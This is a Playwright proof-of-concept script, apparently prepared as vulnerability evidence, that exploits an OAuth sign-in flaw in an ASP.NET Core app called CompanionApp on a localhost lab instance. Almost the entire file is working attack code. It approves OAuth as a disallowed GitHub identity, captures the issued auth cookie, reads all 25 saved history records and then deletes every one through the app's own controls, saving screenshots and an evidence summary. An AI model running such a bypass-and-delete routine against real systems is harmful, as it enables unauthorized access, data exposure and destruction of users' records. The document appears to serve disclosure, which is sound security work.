import { chromium } from 'playwright';
import fs from 'node:fs';
import path from 'node:path';

const baseUrl = process.env.APP_BASE_URL ?? 'http://127.0.0.1:5259';
const output = process.env.EVIDENCE_DIR ?? path.resolve('evidence');
fs.mkdirSync(output, { recursive: true });

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const context = await browser.newContext({
  viewport: { width: 1440, height: 900 },
  deviceScaleFactor: 1,
  ignoreHTTPSErrors: true,
});
const page = await context.newPage();

async function evidence(name, content) {
  fs.writeFileSync(path.join(output, name), content);
}

try {
  // START: ordinary OAuth authorization reached from the protected product route.
  await page.goto(`${baseUrl}/history`, { waitUntil: 'domcontentloaded' });
  await page.waitForURL(url => url.hostname === '127.0.0.1' && url.port === '7001');
  await page.getByRole('heading', { name: 'Authorize CompanionApp' }).waitFor();
  await page.getByText('outsider-researcher').waitFor();
  await page.screenshot({ path: path.join(output, '01-start.png'), fullPage: true });

  // EXPLOIT: normal OAuth approval; the app calls Fail(), but ASP.NET Core signs in.
  await page.getByRole('button', { name: 'Authorize application' }).click();
  await page.waitForURL('**/history', { timeout: 30_000 });
  await page.getByRole('heading', { name: 'History' }).waitFor();
  await page.getByText('25 requests').waitFor();

  const cookies = await context.cookies();
  await evidence('authenticated-cookies.json', JSON.stringify(cookies, null, 2));
  const authCookie = cookies.find(cookie =>
    cookie.name === '.AspNetCore.CompanionAppCookie' ||
    cookie.name.includes('CompanionAppCookie') ||
    (cookie.domain === '127.0.0.1' &&
      cookie.path === '/' &&
      !cookie.name.startsWith('.AspNetCore.Correlation.') &&
      !cookie.name.startsWith('.AspNetCore.OpenIdConnect.'))
  );
  if (!authCookie) {
    throw new Error(`Rejected GitHub identity reached protected History but no application cookie was identifiable: ${cookies.map(c => c.name).join(', ')}`);
  }

  const rows = page.locator('tr.request-detail-row');
  if (await rows.count() !== 25) {
    throw new Error(`Expected 25 product history records, found ${await rows.count()}.`);
  }

  // Wait until the product's own JS listener has registered on HistoryTable.
  await page.waitForFunction(() => {
    const root = document.querySelector('.table-responsive');
    return Boolean(window.requestDetailsPopup && root && root._requestDetailsPopupRegistered === true);
  }, null, { timeout: 15_000 });

  const firstRow = rows.first();
  await firstRow.scrollIntoViewIfNeeded();
  await firstRow.evaluate(row => {
    const rect = row.getBoundingClientRect();
    row.dispatchEvent(new MouseEvent('click', {
      bubbles: true,
      cancelable: true,
      clientX: rect.left + Math.min(40, rect.width / 2),
      clientY: rect.top + Math.min(20, rect.height / 2),
      view: window,
    }));
  });

  const details = firstRow.locator('.request-details-panel');
  await page.waitForFunction(
    panel => panel instanceof HTMLElement && getComputedStyle(panel).display !== 'none',
    await details.elementHandle(),
    { timeout: 10_000 },
  );
  const detailsText = await details.innerText();
  if (!detailsText.includes('SYNTHETIC_ORG_EXPORT_')) {
    throw new Error('Full saved response content was not exposed in the product history details panel.');
  }
  await page.screenshot({ path: path.join(output, '02-exploit.png'), fullPage: true });
  await evidence('exposed-history-details.txt', detailsText);

  // RESULT: use the product's actual history controls to delete the complete set.
  await page.goto(`${baseUrl}/investigator`, { waitUntil: 'networkidle' });
  await page.getByText('Request history').waitFor();

  let deleted = 0;
  while (true) {
    const selector = 'button[aria-label^="Delete history item"]';
    const deleteButtons = page.locator(selector);
    const count = await deleteButtons.count();
    if (count === 0) break;

    await deleteButtons.first().click();
    const confirm = page.locator('button.history-delete.confirm').first();
    await confirm.waitFor({ state: 'visible', timeout: 10_000 });
    await confirm.click();
    await page.waitForFunction(
      ({ selector, expected }) => document.querySelectorAll(selector).length === expected,
      { selector, expected: count - 1 },
      { timeout: 10_000 },
    );
    deleted += 1;

    if (deleted > 30) throw new Error('Delete loop exceeded safety bound.');
  }
  if (deleted !== 25) throw new Error(`Expected to delete 25 history records, deleted ${deleted}.`);

  await page.goto(`${baseUrl}/history`, { waitUntil: 'networkidle' });
  await page.getByText('No requests have been saved yet.').waitFor();
  await page.screenshot({ path: path.join(output, '03-result.png'), fullPage: true });

  await evidence('result.txt', [
    'REJECTED_IDENTITY=outsider-researcher',
    'APPLICATION_ALLOWLIST=approved-operator',
    `AUTH_COOKIE_NAME=${authCookie.name}`,
    'AUTH_COOKIE_ISSUED=true',
    'HISTORY_RECORDS_EXPOSED=25',
    `HISTORY_RECORDS_DELETED=${deleted}`,
    `FINAL_URL=${page.url()}`,
  ].join('\n') + '\n');
  await evidence('final-page.html', await page.content());
} finally {
  await browser.close();
}
